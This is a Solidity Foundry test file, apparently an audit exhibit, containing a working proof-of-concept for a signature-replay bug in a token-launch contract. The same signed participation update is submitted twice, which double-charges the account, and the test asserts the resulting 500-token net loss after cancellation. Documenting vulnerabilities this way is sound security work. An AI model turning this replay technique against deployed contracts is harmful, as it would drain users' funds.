// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_212_L00_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBEEF);
    bytes32 internal constant NEW_PARTICIPATION_ID = keccak256("newParticipation");

    function exploit() internal override {
        _victim(ATTACKER);
        _attacker(ATTACKER);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);

        _setupLaunchGroup();

        // Fund the attacker with enough currency to pay the double charge.
        vm.prank(admin.addr);
        currency.transfer(ATTACKER, 2000 * 10 ** launch.tokenDecimals());

        _setupInitialParticipation();

        uint256 balBefore = currency.balanceOf(ATTACKER);
        _doUpdateTwice();

        uint256 balAfterUpdates = currency.balanceOf(ATTACKER);
        uint256 unit = 10 ** launch.tokenDecimals();

        // First update pays 500, replay pays 1000: total 1500 transferred.
        assertEq(balBefore - balAfterUpdates, 1500 * unit, "attacker did not pay double charge");

        ParticipationInfo memory info = launch.getParticipationInfo(NEW_PARTICIPATION_ID);
        assertEq(info.currencyAmount, 1000 * unit, "recorded currencyAmount should be 1000");

        _cancelNewParticipation();

        uint256 balAfterCancel = currency.balanceOf(ATTACKER);
        // Only 1000 is refunded against 1500 paid -> 500 net loss.
        assertEq(balAfterCancel, balBefore - 500 * unit, "attacker did not suffer net loss");
    }

    function _setupInitialParticipation() private {
        uint256 amount = 500 * 10 ** launch.tokenDecimals();

        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: amount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user1);
        currency.approve(address(launch), amount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _doUpdateTwice() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: NEW_PARTICIPATION_ID,
            userId: testUserId,
            userAddress: ATTACKER,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(ATTACKER);
        currency.approve(address(launch), type(uint256).max);
        launch.updateParticipation(req, sig);
        launch.updateParticipation(req, sig);
        vm.stopPrank();
    }

    function _cancelNewParticipation() private {
        CancelParticipationRequest memory req = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: NEW_PARTICIPATION_ID,
            userId: testUserId,
            userAddress: ATTACKER,
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(ATTACKER);
        launch.cancelParticipation(req, sig);
    }
}
